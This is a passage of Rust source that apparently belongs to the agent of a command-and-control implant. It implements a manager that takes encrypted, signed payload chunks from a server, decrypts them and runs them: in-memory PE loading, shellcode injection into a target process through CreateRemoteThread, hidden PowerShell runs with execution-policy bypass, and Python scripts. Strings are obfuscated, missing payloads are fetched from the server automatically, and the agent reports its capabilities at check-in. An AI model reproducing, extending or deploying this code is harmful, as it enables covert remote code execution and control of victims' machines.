        Ok(mgr)
    }

    pub fn config(&self) -> &DepsConfig {
        &self.cfg
    }

    pub fn set_verify_key(&mut self, key: VerifyingKey) {
        self.verify_key = Some(key);
    }

    pub fn set_outbound(&mut self, tx: tokio::sync::mpsc::Sender<Vec<u8>>) {
        self.outbound = Some(tx);
    }

    /// Adopt cached entries from the store as verified-pending: manifests
    /// are re-verified (defense in depth) and blobs become available as
    /// soon as their dep_key arrives.
    fn restore_cache(&mut self) {
        let entries = self.store.list_cached();
        for entry in entries {
            if let Some(vk) = &self.verify_key {
                if entry.manifest.verify_signature(vk).is_err() {
                    continue;
                }
            }
            let key = key_of(&entry.manifest.id, &entry.manifest.version);
            self.wrapped_keys.insert(key.clone(), entry.wrapped_key);
            self.manifests.insert(key.clone(), entry.manifest);
            self.pending.entry(key).or_insert(None);
        }
    }

    /// Log a dep event: info records go to the agent-deps log file once
    /// the dep system is active (first dep command seen); errors always
    /// hit the in-memory error ring and the file only when the errorsink
    /// dep has activated the sink.
    fn log(&self, level: crate::logging::Level, message: &str, ctx: serde_json::Value) {
        match level {
            crate::logging::Level::Error | crate::logging::Level::Warn => {
                if self.active {
                    crate::logging::log(level, LOG_MODULE, None, message, ctx);
                }
                if level == crate::logging::Level::Error {
                    crate::logging::log_error_event(LOG_MODULE, message);
                }
            }
            _ => {
                if self.active {
                    crate::logging::log(level, LOG_MODULE, None, message, ctx);
                }
            }
        }
    }

    /// Emit a dep_event ledger record on the outbound tasking channel.
    /// Best-effort: without a live session the event is logged locally.
    fn emit_event(&self, id: &str, version: &str, event: &str, sha256: &str) {
        let ev = crate::common::DepEvent {
            r#type: aes_str!("dep_event"),
            id: id.to_string(),
            version: version.to_string(),
            event: event.to_string(),
            sha256: sha256.to_string(),
        };
        self.log(
            crate::logging::Level::Info,
            &format!("dep_event {} {}@{} {}", event, id, version, sha256),
            serde_json::Value::Null,
        );
        if let Some(tx) = &self.outbound {
            if let Ok(data) = serde_json::to_vec(&ev) {
                let _ = tx.try_send(data);
            }
        }
    }

    /// dep_session_key: adopt the per-session wrap key. Memory only; a new
    /// key replaces the old one (old wrapped keys become undecryptable,
    /// which is correct: they belong to the old session).
    pub fn set_session_key(&mut self, key_b64: &str) -> Result<String, String> {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let raw = BASE64
            .decode(key_b64.trim())
            .map_err(|_| aes_str!("dep_session_key: invalid base64"))?;
        if raw.len() != 32 {
            return Err(aes_str!("dep_session_key: key must be 32 bytes"));
        }
        let mut key = [0u8; 32];
        key.copy_from_slice(&raw);
        self.session_key = Some(Zeroizing::new(key));
        Ok(aes_str!("dep session key set"))
    }

    /// dep_key message: {"id","version","wrapped_key"}. Unwraps the master
    /// key with the session wrap key and completes any pending install.
    pub fn handle_dep_key(&mut self, json_b64: &str) -> Result<String, String> {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        #[derive(Deserialize)]
        struct DepKeyMsg {
            id: String,
            version: String,
            wrapped_key: String,
        }
        let raw = BASE64
            .decode(json_b64.trim())
            .map_err(|_| aes_str!("dep_key: invalid base64"))?;
        let msg: DepKeyMsg = serde_json::from_slice(&raw)
            .map_err(|e| format!("{}: {}", aes_str!("dep_key: invalid JSON"), e))?;
        if !valid_dep_id(&msg.id) {
            return Err(aes_str!("dep_key: invalid dep id"));
        }
        let session = match &self.session_key {
            Some(k) => k,
            None => return Err(aes_str!("dep_key: no session key established")),
        };
        let wrapped = hex::decode(msg.wrapped_key.trim())
            .map_err(|_| aes_str!("dep_key: wrapped_key is not valid hex"))?;
        let master = unwrap_master_key(session, &wrapped)?;
        let key = key_of(&msg.id, &msg.version);
        self.keys.insert(key.clone(), Zeroizing::new(master));
        self.wrapped_keys.insert(key.clone(), msg.wrapped_key.clone());

        // Complete a pending install if the ciphertext is already here.
        if self.pending.contains_key(&key) {
            match self.complete_install(&msg.id, &msg.version) {
                Ok(m) => return Ok(m),
                Err(e) => {
                    self.emit_event(&msg.id, &msg.version, &aes_str!("error"), "");
                    return Err(e);
                }
            }
        }
        Ok(format!("{} {}@{}", aes_str!("dep key installed for"), msg.id, msg.version))
    }

    /// dep_manifest: parse, verify the ed25519 signature against the
    /// embedded framework key, and apply the platform/ABI gates.
    pub fn handle_manifest(&mut self, json_b64: &str) -> Result<String, String> {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let raw = BASE64
            .decode(json_b64.trim())
            .map_err(|_| aes_str!("dep_manifest: invalid base64"))?;
        let text = String::from_utf8(raw)
            .map_err(|_| aes_str!("dep_manifest: manifest is not UTF-8"))?;
        let manifest = DepManifest::parse(&text)?;
        let vk = match &self.verify_key {
            Some(k) => k.clone(),
            None => return Err(aes_str!("dep_manifest: verify key not initialized")),
        };
        manifest.verify_signature(&vk)?;
        if !manifest.supports_host() {
            return Err(format!(
                "{}: {} {}",
                aes_str!("dep not supported on platform"),
                Self::host_platform_note(),
                manifest.id
            ));
        }
        if !manifest.abi_compatible() {
            return Err(format!(
                "{}: {} {} {}",
                aes_str!("dep requires agent ABI"),
                manifest.min_agent_abi,
                aes_str!("but agent is"),
                DEP_ABI
            ));
        }
        let key = key_of(&manifest.id, &manifest.version);
        self.manifests.insert(key, manifest.clone());
        self.emit_event(&manifest.id, &manifest.version, &aes_str!("manifest_ok"), &manifest.sha256);
        Ok(format!(
            "{} {}@{} ({})",
            aes_str!("manifest accepted for"),
            manifest.id,
            manifest.version,
            manifest.kind
        ))
    }

    fn host_platform_note() -> String {
        DepManifest::host_platform()
    }

    /// dep_chunk: buffer one chunk (per-chunk sha256 verified before
    /// assembly); when the set completes, verify the whole blob against
    /// the manifest and finish the install (or park it awaiting the key).
    pub fn handle_chunk(&mut self, args: &str) -> Result<String, String> {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let parts: Vec<&str> = args.splitn(6, '|').collect();
        if parts.len() < 5 {
            return Err(aes_str!("usage: dep_chunk|<id>|<version>|<idx>|<total>|<b64>[|<chunk_sha256>]"));
        }
        let (id, version) = (parts[0], parts[1]);
        if !valid_dep_id(id) {
            return Err(aes_str!("dep_chunk: invalid dep id"));
        }
        let key = key_of(id, version);
        let idx: u64 = parts[2].parse().map_err(|_| aes_str!("dep_chunk: bad index"))?;
        let total: u64 = parts[3].parse().map_err(|_| aes_str!("dep_chunk: bad total"))?;
        let bytes = BASE64
            .decode(parts[4])
            .map_err(|_| aes_str!("dep_chunk: invalid base64"))?;

        // Per-chunk sha256 before any buffering (same discipline as
        // file:write_chunk).
        if let Some(announced) = parts.get(5) {
            let actual = sha256_hex(&bytes);
            if !actual.eq_ignore_ascii_case(announced.trim()) {
                return Err(format!(
                    "{} ({} {}, {} {})",
                    aes_str!("dep_chunk: chunk sha256 mismatch; refusing chunk"),
                    aes_str!("announced"),
                    announced.trim(),
                    aes_str!("actual"),
                    actual
                ));
            }
        }

        let assembly = self
            .chunks
            .entry(key.clone())
            .or_insert_with(|| ChunkAssembly::new(total).unwrap_or(ChunkAssembly {
                total: 0,
                received: 0,
                chunks: Vec::new(),
            }));
        if assembly.total != total {
            return Err(aes_str!("dep_chunk: inconsistent total for in-flight transfer"));
        }
        let complete = assembly.push(idx, bytes)?;
        if !complete {
            return Ok(format!("[*] {}/{} {}@{}", idx + 1, total, id, version));
        }

        let ciphertext = match self.chunks.remove(&key) {
            Some(a) => a.assemble()?,
            None => return Err(aes_str!("dep_chunk: assembly vanished")),
        };

        // Whole-blob verification against the verified manifest.
        let manifest = match self.manifests.get(&key) {
            Some(m) => m.clone(),
            None => return Err(aes_str!("dep_chunk: blob arrived without a verified manifest")),
        };
        if ciphertext.len() as u64 != manifest.size {
            return Err(format!(
                "{}: {} != {}",
                aes_str!("dep blob size mismatch"),
                ciphertext.len(),
                manifest.size
            ));
        }
        let actual = sha256_hex(&ciphertext);
        if !actual.eq_ignore_ascii_case(&manifest.sha256) {
            self.emit_event(id, version, &aes_str!("error"), &actual);
            return Err(format!(
                "{}: {} != {}",
                aes_str!("dep blob sha256 mismatch"),
                actual,
                manifest.sha256
            ));
        }

        if self.keys.contains_key(&key) {
            self.complete_install_with(id, version, ciphertext)
        } else {
            self.pending.insert(key, Some(ciphertext));
            self.emit_event(id, version, &aes_str!("awaiting_key"), &actual);
            Ok(format!(
                "{} {}@{} {}",
                aes_str!("dep blob staged for"),
                id,
                version,
                aes_str!("(awaiting dep key)")
            ))
        }
    }

    /// Finish the install for a dep whose ciphertext is pending (in memory
    /// or in the store).
    fn complete_install(&mut self, id: &str, version: &str) -> Result<String, String> {
        let key = key_of(id, version);
        let ciphertext = match self.pending.remove(&key) {
            Some(Some(ct)) => ct,
            Some(None) => self
                .store
                .read_blob(id, version)
                .ok_or_else(|| aes_str!("dep blob missing from cache"))?,
            None => return Err(aes_str!("no pending install for dep")),
        };
        self.complete_install_with(id, version, ciphertext)
    }

    /// Decrypt, install, persist and register one fully verified dep.
    fn complete_install_with(
        &mut self,
        id: &str,
        version: &str,
        ciphertext: Vec<u8>,
    ) -> Result<String, String> {
        let key = key_of(id, version);
        let manifest = self
            .manifests
            .get(&key)
            .cloned()
            .ok_or_else(|| aes_str!("no verified manifest for dep"))?;
        // Re-verify before install: cache-restored manifests were adopted
        // before the session verify key was wired.
        if let Some(vk) = &self.verify_key {
            manifest.verify_signature(vk)?;
        }
        let master = self
            .keys
            .get(&key)
            .ok_or_else(|| aes_str!("no dep key for dep"))?;
        let dep_key = derive_dep_key(master, id, version)?;
        let plaintext = self.cfg.cipher.decrypt(&dep_key, &ciphertext)?;
        let wrapped = self.wrapped_keys.get(&key).cloned().unwrap_or_default();

        // Persist at rest (ciphertext as-is + sidecar metadata).
        self.store
            .store_blob(&manifest, &ciphertext, &wrapped, self.cfg.cipher.as_str())?;

        // Dynamic function layer + capability activation: publish the new
        // dep surface. Engines self-sync from it on their next run
        // . Lock-order law: the install path NEVER
        // takes the extension engine lock while holding the manager lock -
        // an ext job runner holds the engine lock across its auto-fetch
        // wait, so locking it here deadlocked install vs fetch (job never
        // completed, no installed event, manager wedged for every later
        // dep command).

        // errorsink native shim: registering the errorsink dep routes the
        // agent error sink to the file logger.
        if id == aes_str!("errorsink") {
            crate::logging::set_error_sink_active(true);
        }

        self.installed.insert(
            id.to_string(),
            InstalledDep {
                manifest: manifest.clone(),
                payload: Zeroizing::new(plaintext),
            },
        );
        // Publish BEFORE signaling: a woken fetch waiter retries its script
        // immediately and the engine sync must already see the dep live.
        self.publish_engine_surface();
        self.emit_event(id, version, &aes_str!("installed"), &manifest.sha256);
        self.signal_fetch(id);
        Ok(format!(
            "{} {}@{} ({} {})",
            aes_str!("dep installed:"),
            id,
            version,
            manifest.kind,
            aes_str!("ready")
        ))
    }

    /// Publish the engine-visible dep surface: the
    /// capability-group mask over every installed dep, the dynamic-layer
    /// dep ids, and the rules-kind payloads. Brief RwLock write; readers
    /// (engine sync) never hold another lock while reading.
    fn publish_engine_surface(&self) {
        let mut mask = 0u8;
        let mut layers = std::collections::BTreeSet::new();
        let mut rules = std::collections::BTreeMap::new();
        for dep in self.installed.values() {
            mask |= crate::agent::scripting::depstub::group_mask_for_dep(
                &dep.manifest.id,
                &dep.manifest.capabilities,
            );
            layers.insert(dep.manifest.id.clone());
            if dep.manifest.kind == aes_str!("rules") {
                rules.insert(
                    format!("dep_rules:{}", dep.manifest.id),
                    String::from_utf8_lossy(&dep.payload).into_owned(),
                );
            }
        }
        crate::agent::scripting::depstub::publish_surface(mask, layers, rules);
    }

    fn signal_fetch(&self, id: &str) {
        if let Some(sig) = self.fetch_signals.get(id) {
            if let Ok(mut done) = sig.0.lock() {
                *done = true;
            }
            sig.1.notify_all();
        }
    }

    /// Purge one dep (or all) from the installed set, pending queues and
    /// the store. Emits dep_event purge per removed dep.
    pub fn purge(&mut self, id: &str) -> Result<String, String> {
        if id == aes_str!("all") {
            let ids: Vec<String> = self.installed.keys().cloned().collect();
            for dep_id in &ids {
                let (v, s) = self
                    .installed
                    .get(dep_id)
                    .map(|d| (d.manifest.version.clone(), d.manifest.sha256.clone()))
                    .unwrap_or_default();
                self.emit_event(dep_id, &v, &aes_str!("purge"), &s);
            }
            self.installed.clear();
            self.pending.clear();
            self.chunks.clear();
            self.keys.clear();
            self.wrapped_keys.clear();
            self.manifests.clear();
            self.store.purge();
            crate::logging::set_error_sink_active(false);
            // Surface drops every layer/activation (engines re-register the
            // DEP_MISSING stubs on their next sync - fix/dep-chunk-stage).
            self.publish_engine_surface();
            return Ok(aes_str!("purged all deps"));
        }
        if !valid_dep_id(id) {
            return Err(aes_str!("dep_purge: invalid dep id"));
        }
        let mut removed = false;
        if let Some(dep) = self.installed.remove(id) {
            self.emit_event(id, &dep.manifest.version, &aes_str!("purge"), &dep.manifest.sha256);
            removed = true;
        }
        if id == aes_str!("errorsink") {
            crate::logging::set_error_sink_active(false);
        }
        let prefix = format!("{}@", id);
        self.pending.retain(|k, _| !k.starts_with(&prefix));
        self.chunks.retain(|k, _| !k.starts_with(&prefix));
        self.keys.retain(|k, _| !k.starts_with(&prefix));
        self.wrapped_keys.retain(|k, _| !k.starts_with(&prefix));
        self.manifests.retain(|k, _| !k.starts_with(&prefix));
        removed |= self.store.remove(id) > 0;
        if removed {
            // Re-publish: the purged dep's layer/activation disappears.
            self.publish_engine_surface();
            Ok(format!("{} {}", aes_str!("purged dep"), id))
        } else {
            Ok(format!("{} {}", aes_str!("dep not present:"), id))
        }
    }

    /// dep_list reply payload.
    pub fn list_json(&self) -> String {
        let installed: Vec<serde_json::Value> = self
            .installed
            .values()
            .map(|d| {
                serde_json::json!({
                    "id": d.manifest.id,
                    "version": d.manifest.version,
                    "kind": d.manifest.kind,
                    "capabilities": d.manifest.capabilities,
                    "sha256": d.manifest.sha256,
                })
            })
            .collect();
        let cached: Vec<DepRef> = self.cached_refs();
        serde_json::json!({
            "dep_abi": DEP_ABI,
            "platform": DepManifest::host_platform(),
            "mode": match self.cfg.mode { DepMode::Disk => "disk", DepMode::Memory => "memory" },
            "cipher": self.cfg.cipher.as_str(),
            "installed": installed,
            "cached": cached,
        })
        .to_string()
    }

    fn cached_refs(&self) -> Vec<DepRef> {
        self.store
            .list_cached()
            .iter()
            .map(|e| DepRef {
                id: e.manifest.id.clone(),
                version: e.manifest.version.clone(),
                sha256: e.manifest.sha256.clone(),
            })
            .collect()
    }

    /// Capability set reported at check-in: the union of installed dep
    /// capabilities plus the "core" static layer marker.
    pub fn capabilities(&self) -> Vec<String> {
        let mut caps: Vec<String> = vec![aes_str!("core")];
        for dep in self.installed.values() {
            for c in &dep.manifest.capabilities {
                if !caps.contains(c) {
                    caps.push(c.clone());
                }
            }
        }
        caps
    }

    pub fn is_installed(&self, id: &str) -> bool {
        self.installed.contains_key(id)
    }

    /// Installed version of one dep (pragma ">=version" checks).
    pub fn installed_version(&self, id: &str) -> Option<String> {
        self.installed.get(id).map(|d| d.manifest.version.clone())
    }

    /// Execute one function of an installed dep. Currently each dep
    /// exposes one entry point ("run"); fn_name is reserved for multi-fn
    /// deps and must be "run" for now.
    pub fn dispatch(&self, id: &str, fn_name: &str, args_json: &str) -> Result<String, String> {
        if fn_name != aes_str!("run") {
            return Err(format!(
                "{}: '{}'",
                aes_str!("unknown dep function"),
                fn_name
            ));
        }
        let dep = self
            .installed
            .get(id)
            .ok_or_else(|| format!("{}: '{}'", aes_str!("dep not installed"), id))?;
        let args: Vec<String> = serde_json::from_str(args_json).unwrap_or_default();
        let payload: &[u8] = &dep.payload;
        match dep.manifest.kind.as_str() {
            "rhai" => {
                let source = String::from_utf8_lossy(payload).into_owned();
                let mut em = ExtensionManager::new();
                Ok(em.run_script(&source, args))
            }
            "pe" => {
                let bytes = payload.to_vec();
                unsafe { crate::agent::inmem::pe_loader::load_pe(&bytes) }
            }
            "shellcode" => {
                // the injection backends are compiled out of
                // skeleton builds; answer with the DEP_MISSING contract instead
                // of dragging the machinery into the binary.
                #[cfg(not(feature = "dep-injection"))]
                {
                    let _ = args_json;
                    Err(crate::agent::scripting::depstub::dep_missing_error(
                        crate::agent::scripting::depstub::DEP_INJECTIONPACK,
                        "dep:shellcode",
                    ))
                }
                #[cfg(feature = "dep-injection")]
                {
                    let bytes = payload.to_vec();
                    let pid: Option<u32> = serde_json::from_str::<serde_json::Value>(args_json)
                        .ok()
                        .and_then(|v| v.get("pid").and_then(|p| p.as_u64()))
                        .map(|p| p as u32);
                    match pid {
                        Some(p) => crate::agent::injection::inject_remote_create_thread(p, &bytes),
                        None => crate::agent::injection::inject_self(&bytes),
                    }
                }
            }
            "ps1" => run_ps1_dep(payload),
            "py" => {
                let code = String::from_utf8_lossy(payload).into_owned();
                Ok(crate::agent::scripting::python_exec_code(&code))
            }
            "rules" => {
                // Rules are data: already pushed into the engine state at
                // install time; dispatch returns them for inspection.
                Ok(String::from_utf8_lossy(payload).into_owned())
            }
            other => Err(format!("{}: '{}'", aes_str!("unsupported dep kind"), other)),
        }
    }

    /// Register (or fetch) the completion signal for one dep id.
    fn fetch_signal(&mut self, id: &str) -> FetchSignal {
        self.fetch_signals
            .entry(id.to_string())
            .or_insert_with(|| Arc::new((Mutex::new(false), Condvar::new())))
            .clone()
    }

    /// Dispatch wrapper for the script path: installed dep -> output,
    /// anything else -> clear "Error: ..." string, logged. Never panics.
    fn dispatch_friendly(&self, id: &str, fn_name: &str, args_json: &str) -> String {
        match self.dispatch(id, fn_name, args_json) {
            Ok(out) => out,
            Err(e) => {
                self.log(crate::logging::Level::Error, &e, serde_json::Value::Null);
                format!("Error: {}", e)
            }
        }
    }
}

/// Script-facing dep call with the auto-fetch stub. The manager lock is
/// NEVER held across a wait: install completion runs on the command
/// handler thread and needs the same lock. Waits park only the script
/// thread (a spawn_blocking worker) on the per-dep Condvar.
pub fn call_with_fetch_shared(
    mgr: &Arc<Mutex<DepManager>>,
    id: &str,
    fn_name: &str,
    args_json: &str,
) -> String {
    if !valid_dep_id(id) {
        return format!("Error: invalid dep id '{}'", id);
    }
    let installed = mgr.lock().map(|m| m.is_installed(id)).unwrap_or(false);
    if !installed {
        if let Err(e) = request_and_wait_shared(mgr, id) {
            if let Ok(m) = mgr.lock() {
                m.emit_event(id, "", &aes_str!("error"), "");
                m.log(crate::logging::Level::Error, &e, serde_json::Value::Null);
            }
            return format!("Error: {}", e);
        }
    }
    match mgr.lock() {
        Ok(m) => m.dispatch_friendly(id, fn_name, args_json),
        Err(_) => format!("Error: {}", aes_str!("dep manager lock poisoned")),
    }
}

/// Auto-fetch stub: request a missing dep from the server and wait, with
/// three jittered attempts inside the total timeout budget. The manager
/// lock is taken only for short checks/emits, never across a wait.
fn request_and_wait_shared(mgr: &Arc<Mutex<DepManager>>, id: &str) -> Result<(), String> {
    let (signal, total) = {
        let mut m = mgr.lock().map_err(|_| aes_str!("dep manager lock poisoned"))?;
        if !m.cfg.auto_fetch {
            return Err(format!(
                "{} '{}' {}",
                aes_str!("dep"),
                id,
                aes_str!("is not installed and auto-fetch is disabled (RCM_DEP_AUTO_FETCH)")
            ));
        }
        (m.fetch_signal(id), m.cfg.fetch_timeout)
    };
    let per_attempt = total / 3;
    for attempt in 1..=3u32 {
        {
            let m = mgr.lock().map_err(|_| aes_str!("dep manager lock poisoned"))?;
            if m.is_installed(id) {
                return Ok(());
            }
            m.emit_event(id, "", &aes_str!("request"), "");
        }
        // Jitter: up to one quarter of the per-attempt budget.
        let jitter_ms = if per_attempt.as_millis() > 0 {
            rand::thread_rng().gen_range(0..=(per_attempt.as_millis() as u64 / 4).max(1))
        } else {
            0
        };
        let wait_for = per_attempt + std::time::Duration::from_millis(jitter_ms);
        let done = signal.0.lock().map_err(|e| e.to_string())?;
        let (guard, _) = signal
            .1
            .wait_timeout(done, wait_for)
            .map_err(|e| e.to_string())?;
        let signaled = *guard;
        drop(guard);
        let m = mgr.lock().map_err(|_| aes_str!("dep manager lock poisoned"))?;
        if signaled || m.is_installed(id) {
            return Ok(());
        }
        m.log(
            crate::logging::Level::Warn,
            &format!("auto-fetch attempt {}/3 for dep '{}' expired", attempt, id),
            serde_json::Value::Null,
        );
    }
    Err(format!(
        "{} '{}' {} {}s",
        aes_str!("auto-fetch of dep"),
        id,
        aes_str!("timed out after"),
        total.as_secs()
    ))
}

/// Run a ps1 dep through the hidden PowerShell runner: no profile,
/// non-interactive, hidden window, execution-policy bypass, output
/// captured with a timeout. The script is staged to a random temp file
/// because -File is path-based; the file is removed afterwards.
#[cfg(target_os = "windows")]
fn run_ps1_dep(script: &[u8]) -> Result<String, String> {
    let name = format!("{}_{:016x}.ps1", aes_str!("rcm_ps"), rand::random::<u64>());
    let path = std::env::temp_dir().join(name);
    std::fs::write(&path, script).map_err(|e| format!("{}: {}", aes_str!("ps1 stage failed"), e))?;
    let cmd = format!(
        "powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -File \"{}\"",
        path.to_string_lossy()
    );
    let (out, err, code) =
        crate::utils::execute_shell_command_timeout(&cmd, std::time::Duration::from_secs(300));
    let _ = std::fs::remove_file(&path);
    if code == 0 {
        Ok(out)
    } else {
        Err(format!("{} ({}): {}", aes_str!("ps1 exit"), code, err))
    }
}

#[cfg(not(target_os = "windows"))]
fn run_ps1_dep(_script: &[u8]) -> Result<String, String> {
    Err(aes_str!("ps1 deps are Windows only"))
}

// ── Global manager ─────────────────────────────────────────────────────

static MANAGER: OnceLock<Arc<Mutex<DepManager>>> = OnceLock::new();

/// Infallible memory-only fallback for the lazy path: the dep system must
/// never be the reason the agent fails to start.
fn memory_fallback_manager() -> DepManager {
    match DepManager::with_config(DepsConfig {
        mode: DepMode::Memory,
        ..DepsConfig::default()
    }) {
        Ok(m) => m,
        Err(_) => DepManager {
            cfg: DepsConfig::default(),
            store: Box::new(MemoryOnly::new()),
            manifests: HashMap::new(),
            keys: HashMap::new(),
            wrapped_keys: HashMap::new(),
            installed: HashMap::new(),
            pending: HashMap::new(),
            chunks: HashMap::new(),
            session_key: None,
            verify_key: None,
            outbound: None,
            fetch_signals: HashMap::new(),
            active: false,
        },
    }
}

fn global_arc() -> &'static Arc<Mutex<DepManager>> {
    MANAGER.get_or_init(|| {
        let cfg = DepsConfig::from_env_lenient();
        Arc::new(Mutex::new(
            DepManager::with_config(cfg).unwrap_or_else(|_| memory_fallback_manager()),
        ))
    })
}

/// Strict startup initialization: validates RCM_DEP_* (and builds the
/// disk cache) with fail-fast errors. Idempotent: an already-initialized
/// global is kept, but the env is still validated so typos surface.
pub fn init_from_env() -> Result<(), String> {
    let cfg = DepsConfig::from_env()?;
    if MANAGER.get().is_none() {
        let mgr = DepManager::with_config(cfg)?;
        // A concurrent lazy init won the race; that instance used the
        // same env-derived config, so keeping it is correct.
        let _ = MANAGER.set(Arc::new(Mutex::new(mgr)));
    }
    Ok(())
}

fn lock_global() -> Result<std::sync::MutexGuard<'static, DepManager>, String> {
    global_arc()
        .lock()
        .map_err(|_| aes_str!("dep manager lock poisoned"))
}

/// Wire the manager into the live agent: framework verify key (manifest
/// verification) and the outbound tasking channel (dep_event). Called once
/// per session setup; each piece can be re-set on reconnect. The shared
/// extension engine is NOT touched here: engines
/// pull the dep surface lazily, so session setup never blocks on the
/// engine lock while an ext job holds it across an auto-fetch wait.
pub fn wire_session(
    verify_key: &VerifyingKey,
    tx: tokio::sync::mpsc::Sender<Vec<u8>>,
) {
    if let Ok(mut mgr) = global_arc().lock() {
        mgr.active = true;
        mgr.set_verify_key(*verify_key);
        mgr.set_outbound(tx);
        // A fresh session key invalidates old wrapped keys; drop them so a
        // stale dep_key from a previous session can never be unwrapped.
        mgr.session_key = None;
        mgr.keys.clear();
    }
}

/// Verify key only (no outbound channel): hibernation mode wires this so
/// manifest verification works; dep_event output stays in the local log
/// until a full session is wired.
pub fn wire_verify_key(verify_key: &VerifyingKey) {
    if let Ok(mut mgr) = global_arc().lock() {
        mgr.set_verify_key(*verify_key);
    }
}

/// Capability set report attached to the check-in payload:
/// {dep_abi, platform, capabilities, cached_deps}.
pub fn checkin_report() -> Option<crate::common::DepReport> {
    let mgr = lock_global().ok()?;
    Some(crate::common::DepReport {
        dep_abi: DEP_ABI.to_string(),
        platform: DepManifest::host_platform(),
        capabilities: mgr.capabilities(),
        cached_deps: mgr
            .cached_refs()
            .iter()
            .map(|r| crate::common::CachedDep {
                id: r.id.clone(),
                version: r.version.clone(),
                sha256: r.sha256.clone(),
            })
            .collect(),
    })
}

// ── Command entry point (called from the handler router) ───────────────

/// Handle one dep_* tasking command. All failure modes become a normal
/// error reply (exit code 1) - the dep system never takes the agent down.
pub(crate) fn handle_dep_command(cmd: &str, req_id: u64) -> DispatchResult {
    let _ = req_id;
    let result = handle_dep_command_inner(cmd);
    match result {
        Ok(msg) => DispatchResult::Reply(msg, String::new(), 0, AgentAction::None),
        Err(e) => {
            crate::logging::log_error_event(LOG_MODULE, &e);
            DispatchResult::Reply(String::new(), e, 1, AgentAction::None)
        }
    }
}

fn handle_dep_command_inner(cmd: &str) -> Result<String, String> {
    let mut mgr = lock_global()?;
    mgr.active = true;
    if let Some(args) = cmd.strip_prefix("dep_session_key|") {
        return mgr.set_session_key(args);
    }
    if let Some(args) = cmd.strip_prefix("dep_key|") {
        return mgr.handle_dep_key(args);
    }
    if let Some(args) = cmd.strip_prefix("dep_manifest|") {
        return mgr.handle_manifest(args);
    }
    if let Some(args) = cmd.strip_prefix("dep_chunk|") {
        return mgr.handle_chunk(args);
    }
    if let Some(args) = cmd.strip_prefix("dep_purge ") {
        return mgr.purge(args.trim());
    }
    if cmd == "dep_list" {
        return Ok(mgr.list_json());
    }
    if let Some(args) = cmd.strip_prefix("dep_fetch ") {
        let arg = args.trim();
        let (id, version) = match arg.split_once('@') {
            Some((i, v)) => (i, v),
            None => (arg, ""),
        };
        if !valid_dep_id(id) {
            return Err(aes_str!("dep_fetch: invalid dep id"));
        }
        mgr.emit_event(id, version, &aes_str!("request"), "");
        return Ok(format!("{} {}", aes_str!("fetch requested for dep"), arg));
    }
    Err(format!("{}: '{}'", aes_str!("unknown dep command"), cmd))
}

// ── Scripting bridge helpers (used by agent/scripting/deps.rs) ─────────

// ── fix/dep-content: deps_host bridge ──────────────────────────────────
// The scripting deps_host layer (pragma scan, DEP_MISSING retry) drives
// auto-fetch through these; they are crate-visible, not engine-registered.

/// Shared handle to the process-global manager.
pub(crate) fn global_manager() -> Arc<Mutex<DepManager>> {
    global_arc().clone()
}

/// Fetch-on-demand: a no-op when the dep is already installed, otherwise
/// the bounded auto-fetch stub (dep_event request -> jittered waits). The
/// manager lock is never held across a wait.
pub(crate) fn ensure_installed(mgr: &Arc<Mutex<DepManager>>, id: &str) -> Result<(), String> {
    if mgr.lock().map(|m| m.is_installed(id)).unwrap_or(false) {
        return Ok(());
    }
    request_and_wait_shared(mgr, id)
}

/// true when `have` is a strict semver >= `want`.
pub(crate) fn semver_satisfies_min(have: &str, want: &str) -> bool {
    match (parse_semver(have), parse_semver(want)) {
        (Some(h), Some(w)) => h >= w,
        _ => false,
    }
}
// ── end fix/dep-content ────────────────────────────────────────────────

/// Script-facing call with auto-fetch stub. Never panics; failures come
/// back as "Error: ..." strings and are logged to the dep log.
pub fn script_dep_call(id: &str, fn_name: &str, args_json: &str) -> String {
    call_with_fetch_shared(global_arc(), id, fn_name, args_json)
}

/// JSON array of installed deps for scripts.
pub fn script_dep_list() -> String {
    match lock_global() {
        Ok(mgr) => mgr.list_json(),
        Err(e) => format!("{{\"error\":\"{}\"}}", e),
    }
}

/// Whether a dep is currently installed.
pub fn script_dep_has(id: &str) -> bool {
    lock_global().map(|mgr| mgr.is_installed(id)).unwrap_or(false)
}

/// Purge one dep from a script.
pub fn script_dep_purge(id: &str) -> String {
    match lock_global() {
        Ok(mut mgr) => match mgr.purge(id) {
            Ok(m) => m,
            Err(e) => format!("Error: {}", e),
        },
        Err(e) => format!("Error: {}", e),
    }
}

/// Rules payload of a rules-kind dep (empty string when absent). Rules
/// are data passed to the engine state, not executable code.
pub fn script_dep_rules(id: &str) -> String {
    match lock_global() {
        Ok(mgr) => match mgr.installed.get(id) {
            Some(dep) if dep.manifest.kind == "rules" => {
                String::from_utf8_lossy(&dep.payload).into_owned()
            }
            _ => String::new(),
        },
        Err(_) => String::new(),
    }
}

// ── Unit tests ─────────────────────────────────────────────────────────

#[cfg(test)]
mod tests {
    use super::*;
    use ed25519_dalek::{Signer, SigningKey};

    fn test_signing_key() -> SigningKey {
        // Deterministic key for reproducible tests.
        SigningKey::from_bytes(&[7u8; 32])
    }

    fn sign_manifest(key: &SigningKey, m: &mut DepManifest) {
        let msg = m.canonical_signed_bytes().unwrap();
        let sig = key.sign(&msg);
        m.signature = hex::encode(sig.to_bytes());
    }

    fn test_manifest(id: &str, version: &str, key: &SigningKey) -> DepManifest {
        let mut m = DepManifest {
            id: id.to_string(),
            version: version.to_string(),
            sha256: "0".repeat(64),
            size: 0,
            platforms: vec!["*".to_string()],
            min_agent_abi: "1.0.0".to_string(),
            min_server: "0.1.0".to_string(),
            capabilities: vec!["test".to_string()],
            kind: "rhai".to_string(),
            signature: String::new(),
        };
        sign_manifest(key, &mut m);
        m
    }

    fn test_config(dir: &Path, mode: DepMode) -> DepsConfig {
        DepsConfig {
            cipher: DepCipher::Aes256Gcm,
            mode,
            cache_dir: dir.to_path_buf(),
            auto_fetch: true,
            fetch_timeout: std::time::Duration::from_secs(2),
        }
    }

    /// Full mock-transfer install: session key -> manifest -> key ->
    /// chunks. Returns the configured manager and the plaintext payload.
    fn install_via_mock_transfer(
        mgr: &mut DepManager,
        id: &str,
        version: &str,
        payload: &[u8],
        chunk_size: usize,
    ) {
        use base64::{engine::general_purpose::STANDARD as BASE64, Engine as _};
        let sk = test_signing_key();
